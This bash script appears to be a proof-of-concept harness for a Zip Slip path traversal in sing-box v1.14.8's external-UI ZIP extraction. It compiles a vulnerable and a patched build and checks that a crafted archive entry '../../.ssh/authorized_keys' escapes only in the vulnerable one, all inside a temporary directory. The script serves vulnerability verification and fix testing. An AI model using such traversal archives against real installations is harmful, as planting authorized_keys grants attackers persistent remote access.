#!/usr/bin/env bash
# SingWormhole — sing-box v1.14.8 external-UI ZIP path traversal (Zip Slip).
#
# Builds the REAL experimental/clashapi/server_resources.go twice:
#   * vuln  : v1.14.8 tag (commit b5576563) -- vulnerable `saveDirectory` join
#   * fixed : same file with upstream fix e001d60a ("Fix external UI ZIP
#             extraction path traversal", 2026-12-07) applied.
# Both are compiled against the minimal local shims (import paths only); every
# extraction function body is byte-identical to the corresponding upstream code.
#
# The hostile ZIP contains "../../.ssh/authorized_keys". The vulnerable build
# writes it OUTSIDE the external_ui directory; the fixed build rejects it with
# "invalid external UI archive entry".
#
# exit 0 == vulnerable escape reproduced AND fixed build blocks it.
set -u
cd "$(dirname "$0")"

export GOTOOLCHAIN=local GOFLAGS=-mod=mod GOPROXY=off CGO_ENABLED=0
GO=go
command -v "$GO" >/dev/null 2>&1 || { echo "go toolchain not found"; exit 2; }

WORK="$(mktemp -d)"
trap 'rm -rf "$WORK"' EXIT
mkdir -p "$WORK/bin"

echo "=== [1/4] build VULNERABLE (sing-box v1.14.8 downloadZIP) ==="
"$GO" build -tags vuln -o "$WORK/bin/vuln" ./cmd || { echo "vulnerable build failed"; exit 2; }

echo "=== [2/4] build FIXED (upstream e001d60 patch) ==="
"$GO" build -tags fixed -o "$WORK/bin/fixed" ./cmd || { echo "fixed build failed"; exit 2; }

python3 make_zip.py "$WORK/ui.zip"

echo
echo "=== [3/4] VULNERABLE extraction (external_ui = \$WORK/vulnroot/box/ui) ==="
mkdir -p "$WORK/vulnroot/box/ui"
"$WORK/bin/vuln" "$WORK/ui.zip" "$WORK/vulnroot/box/ui"
VRC=$?
echo "    [vulnerable exit: $VRC]"
SENS="$WORK/vulnroot/.ssh/authorized_keys"
VULN_OK=0
if [ -f "$SENS" ] && grep -q 'SINGWORMHOLE-PWNED' "$SENS"; then
  echo "    escaped file written OUTSIDE external_ui -> $SENS"
  echo "    contents: $(cat "$SENS")"
  VULN_OK=1
else
  echo "    expected escape file was not created"
fi

echo
echo "=== [4/4] FIXED extraction (external_ui = \$WORK/fixedroot/box/ui) ==="
mkdir -p "$WORK/fixedroot/box/ui"
"$WORK/bin/fixed" "$WORK/ui.zip" "$WORK/fixedroot/box/ui"
FRC=$?
echo "    [fixed exit: $FRC]"
FSENS="$WORK/fixedroot/.ssh/authorized_keys"
FIXED_OK=0
if [ ! -e "$FSENS" ]; then
  echo "    traversal blocked: no file written outside external_ui"
  FIXED_OK=1
else
  echo "    FIXED BUILD STILL WROTE OUTSIDE THE ROOT: $FSENS"
fi

echo
if [ "$VULN_OK" = "1" ] && [ "$FIXED_OK" = "1" ]; then
  echo "SINGWORMHOLE-PWNED: vulnerable sing-box v1.14.8 downloadZIP wrote a hostile"
  echo "  ../../.ssh/authorized_keys outside the external_ui directory; fixed build"
  echo "  (e001d60) rejects the entry via filepath.IsLocal."
  exit 0
else
  echo "SINGWORMHOLE-FAIL: vuln_ok=$VULN_OK fixed_ok=$FIXED_OK"
  exit 1
fi
